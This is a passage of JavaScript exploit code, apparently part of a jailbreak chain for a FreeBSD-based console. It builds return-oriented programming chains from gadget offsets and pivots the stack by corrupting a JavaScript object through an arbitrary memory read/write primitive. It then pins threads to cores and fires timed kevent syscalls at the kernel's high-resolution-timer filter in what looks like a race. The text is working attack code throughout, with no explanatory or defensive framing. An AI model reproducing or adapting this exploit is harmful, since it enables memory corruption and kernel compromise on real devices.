leave: g(off.wk_LEAVE_RET),
add: g(0x80f67), cmove: g(0x91fae),
pushRax: g(0x58dd3), cpuid: g(0x4af150),
rdtsc: libkernelBase.add32(HRT_A5_TIMING_RVAS.rdtsc),
ret: g(off.wk_POP_RAX_RET).add32(1)
};
const bytesAt = function (addr, expected) {
try {
for (let i = 0; i < expected.length; i++)
if ((p.read1(addr.add32(i)) & 0xff) !== expected[i])
return false;
return true;
} catch (_) { return false; }
};
const cpuidBytes = [0x53,0x89,0xf1,0x89,0xf8,0x0f,0xa2,0x89,
0xc9,0x48,0xc1,0xe2,0x20,0x48,0xc1,0xe3,0x20,0x89,0xc0,
0x48,0x09,0xca,0x48,0x09,0xd8,0x5b,0xc3];
const rdtscBytes = [0x0f,0x31,0x89,0xc0,0x48,0xc1,0xe2,0x20,
0x48,0x09,0xd0,0xc3];
const keventStubBytes = [0x48,0xc7,0xc0,0x6b,0x01,0x00,0x00,
0x49,0x89,0xca,0x0f,0x05,0x72,0x01,0xc3];
const thrKillStubBytes = [0x48,0xc7,0xc0,0xb1,0x01,0x00,0x00,
0x49,0x89,0xca,0x0f,0x05,0x72,0x01,0xc3];
if (!bytesAt(T.cpuid, cpuidBytes)
|| !bytesAt(T.rdtsc, rdtscBytes)
|| !bytesAt(stubAddr.get(SYS.kevent),
keventStubBytes)
|| !bytesAt(stubAddr.get(SYS.thr_kill),
thrKillStubBytes))
return reject("native-byte-gate");
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const invoke = function (fn) {
try {
const rc = fn() | 0;
return { returned: true, rc: rc,
errno: rc === -1 ? getErrno() : 0 };
} catch (e) {
return { returned: false, rc: -999, errno: -999,
error: (e && e.message) ? e.message : String(e) };
}
};
const bytesEqual = function (a, b, n) {
try {
for (let i = 0; i < n; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
} catch (_) { return false; }
};
const bytesHex = function (a, n) {
try {
let s = "";
for (let i = 0; i < n; i++)
s += (a.u8[i] < 16 ? "0" : "")
+ a.u8[i].toString(16);
return s;
} catch (_) { return "<unreadable>"; }
};
const readI32 = function (a) {
try { return a.dv.getInt32(0, true); }
catch (_) { return -999; }
};
const readQword = function (a) {
return { lo: a.dv.getUint32(0, true) >>> 0,
hi: a.dv.getUint32(4, true) >>> 0 };
};
const u64Cmp = function (a, b) {
if ((a.hi >>> 0) !== (b.hi >>> 0))
return (a.hi >>> 0) < (b.hi >>> 0) ? -1 : 1;
if ((a.lo >>> 0) === (b.lo >>> 0)) return 0;
return (a.lo >>> 0) < (b.lo >>> 0) ? -1 : 1;
};
const u64Delta = function (a, b) {
if (u64Cmp(a, b) < 0) return null;
const alo = a.lo >>> 0, blo = b.lo >>> 0;
const lo = (alo - blo) >>> 0;
const borrow = alo < blo ? 1 : 0;
const hi = ((a.hi >>> 0) - (b.hi >>> 0)
- borrow) >>> 0;
if (hi > 0x1fffff) return null;
const n = hi * 0x100000000 + lo;
return Number.isSafeInteger(n) ? n : null;
};
const qwordNumber = function (v) {
const n = (v.hi >>> 0) * 0x100000000 + (v.lo >>> 0);
return Number.isSafeInteger(n) ? n : null;
};
const median = function (values) {
if (!values.length) return null;
const v = values.slice(0).sort(function (a, b) {
return a - b;
});
const m = (v.length / 2) | 0;
return v.length & 1 ? v[m] : (v[m - 1] + v[m]) / 2;
};
const mad = function (values) {
const m = median(values);
return m === null ? null : median(values.map(function (v) {
return Math.abs(v - m);
}));
};
const waitTask = async function (task, ms) {
let done = false, value = null;
if (!task) return { done: true, value: null };
await Promise.race([
Promise.resolve(task).then(function (v) {
done = true; value = v;
}, function (e) {
done = true; value = { error: String(e) };
}),
new Promise(function (resolve) {
setTimeout(resolve, ms);
})
]);
return { done: done, value: value };
};
const triggerPrepared = function (ctx) {
cellCorrupted = true;
try {
p.write8(mainPivotAddr, ctx.S);
Math.expm1(mainPivotObj);
} finally {
p.write8(mainPivotAddr, mainSavedCell);
cellCorrupted = false;
}
};
const ctxStart = function (c) {
return p.read8(c.P.add32(off.pivot_view_sp));
};
const branchSuffix = function (delta, continueStart,
abortStart) {
return [
T.popRcx, delta, T.add,
T.popRax, T.popRdx,
T.popRcx, T.popRsp,
T.cmove, T.pushRax,
continueStart,
T.popRsp, abortStart
];
};
const appendTsc = function (b, dst) {
return b.args([0, 0]).call(T.cpuid)
.rawRepeat(T.ret, 1).call(T.rdtsc)
.saveRax(dst.addr);
};
const setUserKev = function (b, at, ident, flags, fflags,
data, udata) {
put(b.dv, at, ident);
b.dv.setInt16(at + 8, EVFILT_USER, true);
b.dv.setUint16(at + 10, flags >>> 0, true);
b.dv.setUint32(at + 12, fflags >>> 0, true);
put(b.dv, at + 16, data || 0);
put(b.dv, at + 24, udata || 0);
};
const setHrtKev = function (b, at, ident, flags, data) {
put(b.dv, at, ident);
b.dv.setInt16(at + 8, EVFILT_HRT, true);
b.dv.setUint16(at + 10, flags >>> 0, true);
if (data) put(b.dv, at + 16, data);
};
const userEventMatches = function (b, at, ident, udata) {
try {
return (b.dv.getUint32(at, true) >>> 0)
=== (ident >>> 0)
&& b.dv.getUint32(at + 4, true) === 0
&& b.dv.getInt16(at + 8, true) === EVFILT_USER
&& !(b.dv.getUint16(at + 10, true) & EV_ERROR)
&& (b.dv.getUint32(at + 24, true) >>> 0)
=== (udata >>> 0)
&& b.dv.getUint32(at + 28, true) === 0;
} catch (_) { return false; }
};
const getAffinity = function (dst) {
dst.u8.fill(0);
return invoke(function () {
return sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, dst.addr).i32;
});
};
const setAffinity = function (src) {
return invoke(function () {
return sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, src.addr).i32;
});
};
const getPriority = function (dst) {
dst.u8.fill(0);
return invoke(function () {
return sc(SYS.rtprio_thread, RTP_LOOKUP,
0, dst.addr).i32;
});
};
const setPriority = function (src) {
return invoke(function () {
return sc(SYS.rtprio_thread, RTP_SET,
0, src.addr).i32;
});
};
const mainSavedMask = alloc(0x10), mainSavedPrio = alloc(8);
const mainOneMask = alloc(0x10), mainWorkPrio = alloc(8);
const workerSavedMask = alloc(0x10), workerSavedPrio = alloc(8);
const workerOneMask = alloc(0x10), workerWorkPrio = alloc(8);
const workerReadMaskRc = alloc(8), workerReadPrioRc = alloc(8);
const workerReadDone = alloc(8), tid = alloc(8);
const preflightAll = [mainSavedMask, mainSavedPrio,
mainOneMask, mainWorkPrio, workerSavedMask,
workerSavedPrio, workerOneMask, workerWorkPrio,
workerReadMaskRc, workerReadPrioRc, workerReadDone, tid];
for (let i = 0; i < preflightAll.length; i++)
preflightAll[i].u8.fill(0);
workerReadMaskRc.dv.setUint32(0, RC_SENTINEL, true);
workerReadPrioRc.dv.setUint32(0, RC_SENTINEL, true);
let tscFrequency = null;
try {
const tf = callAddr(libkernelBase.add32(
HRT_A5_TIMING_RVAS.tscFrequency));
const pf = callAddr(libkernelBase.add32(
HRT_A5_TIMING_RVAS.processFrequency));
tscFrequency = qwordNumber(tf);
const processFrequency = qwordNumber(pf);
if (tscFrequency === null || tscFrequency < 100000000
|| tscFrequency > 5000000000
|| processFrequency !== tscFrequency)
return reject("tsc-frequency");
} catch (e) {
return reject("tsc-frequency",
(e && e.message) ? e.message : String(e));
}
result.tscFrequency = tscFrequency;
const mainSavedAffinity = getAffinity(mainSavedMask);
const mainSavedPriority = getPriority(mainSavedPrio);
if (mainSavedAffinity.rc !== 0 || mainSavedPriority.rc !== 0)
return reject("save-main-scheduling", {
affinity: mainSavedAffinity,
priority: mainSavedPriority });
if (!(mainSavedMask.u8[(coreMain / 8) | 0]
& (1 << (coreMain & 7))))
return reject("main-core-not-allowed",
bytesHex(mainSavedMask, 16));
mainOneMask.u8[(coreMain / 8) | 0]
= 1 << (coreMain & 7);
mainWorkPrio.dv.setUint16(0, RTP_PRIO_FIFO, true);
mainWorkPrio.dv.setUint16(2, RTP, true);
workerOneMask.u8[(coreWorker / 8) | 0]
= 1 << (coreWorker & 7);
workerWorkPrio.dv.setUint16(0, RTP_PRIO_FIFO, true);
workerWorkPrio.dv.setUint16(2, WORKER_RTP, true);
let rc = sc(SYS.thr_self, tid.addr).i32;
const mainTid = tid.dv.getUint32(0, true) >>> 0;
if (rc !== 0 || !mainTid)
return reject("thr-self", { rc: rc, tid: mainTid });
rc = sc(SYS.thr_kill, mainTid, 0).i32;
if (rc !== 0)
return reject("signal-zero-preflight", {
rc: rc, errno: getErrno() });
const workerReadCtx = makeCtx("hrt-a5-c0-worker-read", 0x4000);
if (!workerReadCtx) return reject("worker-read-context");
let workerReadBuild = chain(workerReadCtx)
.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, workerSavedMask.addr])
.call(stubAddr.get(SYS.cpuset_getaffinity))
.saveRax(workerReadMaskRc.addr)
.args([RTP_LOOKUP, 0, workerSavedPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(workerReadPrioRc.addr)
.store(workerReadDone.addr, 1)
.end();
layout(workerReadCtx, workerReadBuild.insts,
workerReadBuild.targetIdx);
hrtA5WaitWindowActive = true;
hrtA4TransactionActive = true;
try {
const workerReadTask = rpc("fire", workerReadCtx.S.low,
workerReadCtx.S.hi);
let workerReadResult = await waitTask(workerReadTask, 1000);
if (!workerReadResult.done)
workerReadResult = await waitTask(workerReadTask, 2200);
if (!workerReadResult.done) {
hrtPinnedPhaseUnknown = true;
result.powerCycleRequired = true;
return reject("worker-scheduling-read-unknown");
}
if (workerReadResult.value !== true
|| (p.read4(workerReadDone.addr) >>> 0) !== 1
|| readI32(workerReadMaskRc) !== 0
|| readI32(workerReadPrioRc) !== 0)
return reject("worker-scheduling-read");
if (!(workerSavedMask.u8[(coreWorker / 8) | 0]
& (1 << (coreWorker & 7))))
return reject("worker-core-not-allowed",
bytesHex(workerSavedMask, 16));
const maxNchanges = count + SWEEP_DELTA + 5;
const setup = alloc(0x80);
const changes = alloc(maxNchanges * 0x20 + 0x10);
const bt = alloc(0x10), queryOut = alloc(0x40);
const workerGateOut = alloc(0x20);
const workerGateExpected = alloc(0x20);
const workerPostOut = alloc(0x20);
const workerTimeout = alloc(0x10);
const zeroTimeout = alloc(0x10);
const releaseGate = alloc(0x20);
const targetDelete = alloc(0x20);
const userDelete = alloc(0x20);
const workerReady = alloc(8), workerPinDone = alloc(8);
const workerDone = alloc(8), workerAbort = alloc(8);
const workerEventOk = alloc(8);
const workerWaitRc = alloc(8), workerCmpRc = alloc(8);
const workerSig0Rc = alloc(8), workerPollRc = alloc(8);
const workerGateTsc = alloc(0x10);
const workerSig0Tsc = alloc(0x10);
const workerPollTsc = alloc(0x10);
const mainPreTsc = alloc(0x10), mainPostTsc = alloc(0x10);
const mainRc = alloc(8), mainRestoreDone = alloc(8);
const workerPinRc = alloc(8), workerPrioRc = alloc(8);
const workerPinCheckRc = alloc(8);
const workerPrioCheckRc = alloc(8);
const workerRestoreRc = alloc(8);
const workerRestorePrioRc = alloc(8);
const workerRestoreCheckRc = alloc(8);
const workerRestorePrioCheckRc = alloc(8);
const workerCheckMask = alloc(0x10);
const workerCheckPrio = alloc(8);
const workerRestoredMask = alloc(0x10);
const workerRestoredPrio = alloc(8);
const mainRestoreRc = alloc(8), mainRestorePrioRc = alloc(8);
const mainRestoreCheckRc = alloc(8);
const mainRestorePrioCheckRc = alloc(8);
const mainNativeRestoredMask = alloc(0x10);
const mainNativeRestoredPrio = alloc(8);
const mainCheckMask = alloc(0x10), mainCheckPrio = alloc(8);
const all = [setup, changes, bt, queryOut,
workerGateOut, workerGateExpected, workerPostOut,
workerTimeout, zeroTimeout, releaseGate,
targetDelete, userDelete, workerReady,
workerPinDone, workerDone, workerAbort,
workerEventOk, workerWaitRc, workerCmpRc,
workerSig0Rc, workerPollRc, workerGateTsc,
workerSig0Tsc, workerPollTsc, mainPreTsc,
mainPostTsc, mainRc, mainRestoreDone,
workerPinRc, workerPrioRc, workerPinCheckRc,
workerPrioCheckRc, workerRestoreRc,
workerRestorePrioRc, workerRestoreCheckRc,
workerRestorePrioCheckRc, workerCheckMask,
workerCheckPrio, workerRestoredMask,
workerRestoredPrio, mainRestoreRc,
mainRestorePrioRc, mainRestoreCheckRc,
mainRestorePrioCheckRc, mainNativeRestoredMask,
mainNativeRestoredPrio, mainCheckMask,
mainCheckPrio];
const workerAbortCtx = makeCtx(
"hrt-a5-c0-worker-abort-reused", 0x4000);
const workerActionCtx = makeCtx(
"hrt-a5-c0-worker-action-reused", 0x5000);
const workerVerifyCtx = makeCtx(
"hrt-a5-c0-worker-verify-reused", 0x2000);
const workerWaitCtx = makeCtx(
"hrt-a5-c0-worker-wait-reused", 0x5000);
const measuredCtx = makeCtx(
"hrt-a5-c0-main-reused", 0x5000);
if (!workerAbortCtx || !workerActionCtx
|| !workerVerifyCtx || !workerWaitCtx
|| !measuredCtx)
throw new Error("c0-reusable-context-allocation");
result.workspace = {
reusedAcrossSamples: true,
maxNchanges: maxNchanges,
contextCount: 5,
contextsRelayoutBeforeEachSample: true
};
const runOne = async function (mode, sequence, pairIndex,
point, runCount) {
const near = mode === "NEAR";
const base = (0x41350000 + sequence * 0x10) >>> 0;
const HRT_ID = (base + 1) >>> 0;
const GATE_ID = (base + 2) >>> 0;
const PREDEL_ID = (base + 3) >>> 0;
const FINAL_ID = (base + 4) >>> 0;
const FILL_ID = (base + 5) >>> 0;
const GATE_UDATA = (base ^ 0x0000a501) >>> 0;
const PREDEL_UDATA = (base ^ 0x0000a502) >>> 0;
const FINAL_UDATA = (base ^ 0x0000a503) >>> 0;
const nchanges = runCount + 5;
const sample = {
point: point, count: runCount,
pair: pairIndex, sequence: sequence, mode: mode,
deadlineNs: near
? nearDeadline.ns : 5000000000,
valid: false, stage: null, error: null,
hrtCreationAttempted: false,
hrtAddDeleteCompleted: false,
noRealSignal: true, signalZeroOnly: true,
mainReturned: false, workerDone: false,
cleanupVerified: false, cleanupDeferred: false,
powerCycleRequired: false
};
for (let i = 0; i < all.length; i++) all[i].u8.fill(0);
[workerWaitRc, workerCmpRc, workerSig0Rc,
workerPollRc, mainRc, workerPinRc, workerPrioRc,
workerPinCheckRc, workerPrioCheckRc, workerRestoreRc,
workerRestorePrioRc, workerRestoreCheckRc,
workerRestorePrioCheckRc, mainRestoreRc,
mainRestorePrioRc, mainRestoreCheckRc,
mainRestorePrioCheckRc].forEach(function (a) {
a.dv.setUint32(0, RC_SENTINEL, true);
});
workerTimeout.dv.setUint32(0, 2, true);
if (near) {
bt.dv.setUint32(8,
nearDeadline.lo, true);
bt.dv.setUint32(12,
nearDeadline.hi, true);
} else {
bt.dv.setUint32(0, 5, true);
}
setUserKev(setup, 0x00, GATE_ID,
EV_ADD | EV_CLEAR, 0, 0, GATE_UDATA);
setUserKev(setup, 0x20, PREDEL_ID,
EV_ADD | EV_CLEAR, 0, 0, PREDEL_UDATA);
setUserKev(setup, 0x40, FINAL_ID,
EV_ADD | EV_CLEAR, 0, 0, FINAL_UDATA);
setUserKev(setup, 0x60, FILL_ID,
EV_ADD | EV_CLEAR, 0, 0, 0);
setHrtKev(changes, 0, HRT_ID,
EV_ADD | EV_ONESHOT | EV_DISABLE, bt.addr);
setUserKev(changes, 0x20, GATE_ID, 0,
NOTE_TRIGGER, 0, GATE_UDATA);
for (let i = 0; i < runCount; i++)
setUserKev(changes, (i + 2) * 0x20, FILL_ID,
EV_ADD | EV_CLEAR,
(NOTE_FFCOPY | (i & 0x00ffffff)) >>> 0,
i, 0);
setUserKev(changes, (runCount + 2) * 0x20, PREDEL_ID,
0, NOTE_TRIGGER, 0, PREDEL_UDATA);
setHrtKev(changes, (runCount + 3) * 0x20, HRT_ID,
EV_DELETE, 0);
setUserKev(changes, (runCount + 4) * 0x20, FINAL_ID,
0, NOTE_TRIGGER, 0, FINAL_UDATA);
changes.dv.setUint32(nchanges * 0x20, CANARY0, true);
changes.dv.setUint32(nchanges * 0x20 + 4,
CANARY1, true);
changes.dv.setUint32(nchanges * 0x20 + 8,
(CANARY0 ^ 0xffffffff) >>> 0, true);
changes.dv.setUint32(nchanges * 0x20 + 12,
(CANARY1 ^ 0xffffffff) >>> 0, true);
setUserKev(workerGateExpected, 0, GATE_ID,
EV_CLEAR, 0, 0, GATE_UDATA);
setUserKev(releaseGate, 0, GATE_ID, 0,
NOTE_TRIGGER, 0, GATE_UDATA);
setHrtKev(targetDelete, 0, HRT_ID, EV_DELETE, 0);
let kq = -1, kqCreated = false, workerTask = null;
let workerResult = null, workerComplete = false;
let setupResult = null, mainAttempted = false;
let mainChainReturned = false, queryResult = null;
let mainTouched = false, mainRequested = null;
let mainJsRestore = null, mainJsRestorePrio = null;
let mainRestoredReadback = null;
let targetRemoved = false, targetFallback = null;
let closeResult = null, heldKq = null;
const userDeletes = [];
let workerSchedulingRestored = false;
let mainSchedulingRestored = false;
let cleanupVerified = false;
const workerEnterRc = {
setAffinity: workerPinRc,
setPriority: workerPrioRc,
checkAffinity: workerPinCheckRc,
checkPriority: workerPrioCheckRc
};
const workerLeaveRc = {
restoreAffinity: workerRestoreRc,
restorePriority: workerRestorePrioRc,
checkAffinity: workerRestoreCheckRc,
checkPriority: workerRestorePrioCheckRc
};
const mainLeaveRc = {
restoreAffinity: mainRestoreRc,
restorePriority: mainRestorePrioRc,
checkAffinity: mainRestoreCheckRc,
checkPriority: mainRestorePrioCheckRc
};
try {
if (!workerAbortCtx || !workerActionCtx
|| !workerVerifyCtx || !workerWaitCtx
|| !measuredCtx)
throw new Error("context-allocation");
kq = sc(SYS.kqueue).i32;
if (kq < 0) throw new Error("kqueue");
kqCreated = true;
setupResult = invoke(function () {
return sc(SYS.kevent, kq, setup.addr, 4,
0, 0, 0).i32;
});
if (!setupResult.returned || setupResult.rc !== 0)
throw new Error("setup-user-filters");
let workerAbortBuild = chain(workerAbortCtx)
.store(workerAbort.addr, ABORT);
workerAbortBuild = appendHrtNativeScheduleLeave(
workerAbortBuild, CURRENT_TID,
workerSavedMask, workerSavedPrio,
workerLeaveRc, workerRestoredMask,
workerRestoredPrio)
.store(workerDone.addr, DONE)
.end();
layout(workerAbortCtx, workerAbortBuild.insts,
workerAbortBuild.targetIdx);
const workerAbortStart = ctxStart(workerAbortCtx);
let workerActionBuild = chain(workerActionCtx)
.store(workerEventOk.addr, EVENT_OK);
workerActionBuild = appendTsc(workerActionBuild,
workerGateTsc)
.args([mainTid, 0])
.call(stubAddr.get(SYS.thr_kill))
.saveRax(workerSig0Rc.addr);
workerActionBuild = appendTsc(workerActionBuild,
workerSig0Tsc)
.args([kq, 0, 0, workerPostOut.addr, 1,
zeroTimeout.addr])
.call(stubAddr.get(SYS.kevent))
.saveRax(workerPollRc.addr);
workerActionBuild = appendTsc(workerActionBuild,
workerPollTsc);
workerActionBuild = appendHrtNativeScheduleLeave(
workerActionBuild, CURRENT_TID,
workerSavedMask, workerSavedPrio,
workerLeaveRc, workerRestoredMask,
workerRestoredPrio)
.store(workerDone.addr, DONE)
.end();
layout(workerActionCtx, workerActionBuild.insts,
workerActionBuild.targetIdx);
const workerActionStart = ctxStart(workerActionCtx);
let workerVerifyBuild = chain(workerVerifyCtx)
.args([workerGateOut.addr,
workerGateExpected.addr, 10])
.call(memcmpTarget)
.saveRax(workerCmpRc.addr)
.rawList(branchSuffix(0, workerActionStart,
workerAbortStart))
.seal();
layout(workerVerifyCtx, workerVerifyBuild.insts,
workerVerifyBuild.targetIdx);
const workerVerifyStart = ctxStart(workerVerifyCtx);
let workerWaitBuild = appendHrtNativeScheduleEnter(
chain(workerWaitCtx), CURRENT_TID,
workerOneMask, workerWorkPrio,
workerEnterRc, workerCheckMask,
workerCheckPrio)
.store(workerPinDone.addr, 1)
.store(workerReady.addr, READY)
.args([kq, 0, 0, workerGateOut.addr, 1,
workerTimeout.addr])
.call(stubAddr.get(SYS.kevent))
.saveRax(workerWaitRc.addr)
.rawList(branchSuffix(-1, workerVerifyStart,
workerAbortStart))
.seal();
layout(workerWaitCtx, workerWaitBuild.insts,
workerWaitBuild.targetIdx);
let measuredBuild = appendTsc(chain(measuredCtx),
mainPreTsc)
.args([kq, changes.addr, nchanges, 0, 0, 0])
.call(stubAddr.get(SYS.kevent))
.saveRax(mainRc.addr);
measuredBuild = appendTsc(measuredBuild,
mainPostTsc);
measuredBuild = appendHrtNativeScheduleLeave(
measuredBuild, CURRENT_TID,
mainSavedMask, mainSavedPrio, mainLeaveRc,
mainNativeRestoredMask,
mainNativeRestoredPrio)
.store(mainRestoreDone.addr, 1)
.end();
layout(measuredCtx, measuredBuild.insts,
measuredBuild.targetIdx);
workerTask = rpc("fire", workerWaitCtx.S.low,
workerWaitCtx.S.hi);
const readyDeadline = Date.now()
+ HRT_WORKER_READY_TIMEOUT_MS;
while (Date.now() < readyDeadline
&& (p.read4(workerReady.addr) >>> 0)
!== READY) {}
const workerPinned =
(p.read4(workerReady.addr) >>> 0) === READY
&& (p.read4(workerPinDone.addr) >>> 0) === 1
&& readI32(workerPinRc) === 0
&& readI32(workerPrioRc) === 0
&& readI32(workerPinCheckRc) === 0
&& readI32(workerPrioCheckRc) === 0
&& bytesEqual(workerCheckMask,
workerOneMask, 16)
&& bytesEqual(workerCheckPrio,
workerWorkPrio, 4);
sample.workerPinned = workerPinned;
if (!workerPinned)
throw new Error("worker-native-not-ready");
await new Promise(function (resolve) {
setTimeout(resolve, 5);
});
if (readI32(workerWaitRc) !== RC_SENTINEL
|| (p.read4(workerDone.addr) >>> 0) !== 0)
throw new Error("worker-wait-ended-before-main");
mainTouched = true;
const msa = setAffinity(mainOneMask);
const msp = msa.rc === 0
? setPriority(mainWorkPrio)
: { returned: false, rc: -999, errno: -999 };
const mca = getAffinity(mainCheckMask);
const mcp = getPriority(mainCheckPrio);
mainRequested = { setAffinity: msa,
setPriority: msp, checkAffinity: mca,
checkPriority: mcp,
affinityMatches: mca.rc === 0
&& bytesEqual(mainCheckMask,
mainOneMask, 16),
priorityMatches: mcp.rc === 0
&& bytesEqual(mainCheckPrio,
mainWorkPrio, 4) };
if (msa.rc !== 0 || msp.rc !== 0
|| !mainRequested.affinityMatches
|| !mainRequested.priorityMatches)
throw new Error("main-scheduling-preflight");
mainAttempted = true;
sample.hrtCreationAttempted = true;
result.hrtCreationAttempted = true;
triggerPrepared(measuredCtx);
mainChainReturned = true;
sample.mainReturned = true;
if (readI32(mainRc) === 0) {
sample.hrtAddDeleteCompleted = true;
result.hrtObjectCreatedDuringTest = true;
}
workerResult = await waitTask(workerTask, 1000);
if (!workerResult.done)
workerResult = await waitTask(workerTask, 2200);
workerComplete = workerResult.done
&& workerResult.value === true
&& (p.read4(workerDone.addr) >>> 0) === DONE;
sample.workerDone = workerComplete;
if (readI32(mainRc) === 0 && workerComplete) {
queryOut.u8.fill(0);
queryResult = invoke(function () {
return sc(SYS.kevent, kq, 0, 0,
queryOut.addr, 2,
zeroTimeout.addr).i32;
});
}
} catch (e) {
sample.stage = (e && e.message)
? e.message : String(e);
sample.error = sample.stage;
} finally {
if (workerTask && !workerComplete && kq >= 0) {
try {
sc(SYS.kevent, kq, releaseGate.addr, 1,
0, 0, 0);
} catch (_) {}
workerResult = await waitTask(workerTask, 2300);
workerComplete = workerResult.done
&& workerResult.value === true
&& (p.read4(workerDone.addr) >>> 0) === DONE;
sample.workerDone = workerComplete;
}
const workerSettled = !workerTask || workerComplete;
workerSchedulingRestored = !workerTask
|| (workerComplete
&& readI32(workerRestoreRc) === 0
&& readI32(workerRestorePrioRc) === 0
&& readI32(workerRestoreCheckRc) === 0
&& readI32(workerRestorePrioCheckRc) === 0
&& bytesEqual(workerRestoredMask,
workerSavedMask, 16)
&& bytesEqual(workerRestoredPrio,
workerSavedPrio, 4));
if (mainTouched) {
mainJsRestore = setAffinity(mainSavedMask);
mainJsRestorePrio = setPriority(mainSavedPrio);
const ma = getAffinity(mainCheckMask);
const mp = getPriority(mainCheckPrio);
mainRestoredReadback = {
affinity: ma, priority: mp,
affinityMatches: ma.rc === 0
&& bytesEqual(mainCheckMask,
mainSavedMask, 16),
priorityMatches: mp.rc === 0
&& bytesEqual(mainCheckPrio,
mainSavedPrio, 4)
};
}
const nativeMainRestored = !mainAttempted
|| (mainChainReturned
&& (p.read4(mainRestoreDone.addr) >>> 0) === 1
&& readI32(mainRestoreRc) === 0
&& readI32(mainRestorePrioRc) === 0
&& readI32(mainRestoreCheckRc) === 0
&& readI32(mainRestorePrioCheckRc) === 0
&& bytesEqual(mainNativeRestoredMask,
mainSavedMask, 16)
&& bytesEqual(mainNativeRestoredPrio,
mainSavedPrio, 4));
mainSchedulingRestored = !mainTouched
|| (!!mainJsRestore && mainJsRestore.rc === 0
&& !!mainJsRestorePrio
&& mainJsRestorePrio.rc === 0
&& !!mainRestoredReadback
&& mainRestoredReadback.affinityMatches
&& mainRestoredReadback.priorityMatches
&& nativeMainRestored);
targetRemoved = !mainAttempted
|| (mainChainReturned && readI32(mainRc) === 0);
if (kq >= 0 && !targetRemoved) {
targetFallback = invoke(function () {
return sc(SYS.kevent, kq,
targetDelete.addr, 1, 0, 0, 0).i32;
});
targetRemoved = targetFallback.returned
&& (targetFallback.rc === 0
|| (targetFallback.rc === -1
&& targetFallback.errno === ENOENT));
}
if (kq >= 0 && targetRemoved && workerSettled) {
const deleteUser = function (ident) {
userDelete.u8.fill(0);
setUserKev(userDelete, 0, ident,
EV_DELETE, 0, 0, 0);
return invoke(function () {
return sc(SYS.kevent, kq,
userDelete.addr, 1, 0, 0, 0).i32;
});
};
[GATE_ID, PREDEL_ID, FINAL_ID, FILL_ID]
.forEach(function (ident) {
userDeletes.push(deleteUser(ident));
});
closeResult = invoke(function () {
return sc(SYS.close, kq).i32;
});
if (closeResult.returned
&& closeResult.rc === 0)
kq = -1;
}
const usersRemoved = userDeletes.length === 4
&& userDeletes.every(function (v) {
return v.returned && v.rc === 0;
});
cleanupVerified = !kqCreated
|| (targetRemoved && workerSettled
&& usersRemoved && kq < 0 && !!closeResult
&& closeResult.returned
&& closeResult.rc === 0);
if (!cleanupVerified) {
sample.cleanupDeferred = true;
sample.powerCycleRequired = true;
result.cleanupDeferred = true;
result.powerCycleRequired = true;
hrtDeferredState = true;
if (kq >= 0) {
heldKq = kq;
hrtDeferredKqs.push(kq);
}
}
if (!mainSchedulingRestored
|| !workerSchedulingRestored) {
hrtPinnedPhaseUnknown = true;
sample.powerCycleRequired = true;
result.powerCycleRequired = true;
}
}
const gateExact = readI32(workerWaitRc) === 1
&& readI32(workerCmpRc) === 0
&& userEventMatches(workerGateOut, 0,
GATE_ID, GATE_UDATA);
let queryExact = false, queryOrder = [];
if (queryResult && queryResult.rc === 2) {
const p0 = userEventMatches(queryOut, 0,
PREDEL_ID, PREDEL_UDATA);
const f0 = userEventMatches(queryOut, 0,
FINAL_ID, FINAL_UDATA);
const p1 = userEventMatches(queryOut, 0x20,
PREDEL_ID, PREDEL_UDATA);
const f1 = userEventMatches(queryOut, 0x20,
FINAL_ID, FINAL_UDATA);
queryExact = (p0 && f1) || (f0 && p1);
queryOrder = p0 && f1 ? ["PREDEL", "FINAL"]
: (f0 && p1 ? ["FINAL", "PREDEL"] : []);
}
const pre = readQword(mainPreTsc);
const post = readQword(mainPostTsc);
const gate = readQword(workerGateTsc);
const sig0 = readQword(workerSig0Tsc);
const poll = readQword(workerPollTsc);
const totalCycles = u64Delta(post, pre);
const tailCycles = u64Delta(post, poll);
const totalNs = totalCycles === null ? null
: totalCycles * 1000000000 / tscFrequency;
const tailNs = tailCycles === null ? null
: tailCycles * 1000000000 / tscFrequency;
const tscOrdered = totalCycles !== null
&& tailCycles !== null
&& u64Cmp(pre, gate) <= 0
&& u64Cmp(gate, sig0) <= 0
&& u64Cmp(sig0, poll) <= 0
&& u64Cmp(poll, post) <= 0;
const canaryOk =
changes.dv.getUint32(nchanges * 0x20, true)
=== CANARY0
&& changes.dv.getUint32(nchanges * 0x20 + 4, true)
=== CANARY1
&& changes.dv.getUint32(nchanges * 0x20 + 8, true)
=== ((CANARY0 ^ 0xffffffff) >>> 0)
&& changes.dv.getUint32(nchanges * 0x20 + 12, true)
=== ((CANARY1 ^ 0xffffffff) >>> 0);
sample.valid = !!setupResult && setupResult.rc === 0
&& sample.workerPinned && gateExact
&& (p.read4(workerEventOk.addr) >>> 0) === EVENT_OK
&& (p.read4(workerAbort.addr) >>> 0) === 0
&& readI32(workerSig0Rc) === 0
&& readI32(workerPollRc) === 0
&& mainChainReturned && readI32(mainRc) === 0
&& queryExact && tscOrdered && canaryOk
&& workerSchedulingRestored
&& mainSchedulingRestored && cleanupVerified;
if (!sample.stage && !sample.valid)
sample.stage = "invariant-mismatch";
sample.mainRc = readI32(mainRc);
sample.worker = { waitRc: readI32(workerWaitRc),
gateCompareRc: readI32(workerCmpRc),
exactGate: gateExact,
signalZeroRc: readI32(workerSig0Rc),
predelZeroPollRc: readI32(workerPollRc),
schedulingRestored: workerSchedulingRestored };
sample.main = { query: queryResult,
queryExact: queryExact, queryOrder: queryOrder,
requestedScheduling: mainRequested,
restoredReadback: mainRestoredReadback,
schedulingRestored: mainSchedulingRestored };
sample.tsc = { pre: pre, workerGate: gate,
workerAfterSignalZero: sig0,
workerAfterPredelPoll: poll, post: post,
ordered: tscOrdered };
sample.timingNs = { total: totalNs, tail: tailNs };
sample.changeBufferCanaryIntact = canaryOk;
sample.cleanupVerified = cleanupVerified;
sample.cleanup = { targetRemoved: targetRemoved,
targetFallback: targetFallback,
userDeletes: userDeletes, close: closeResult,
heldKq: heldKq };
return sample;
};
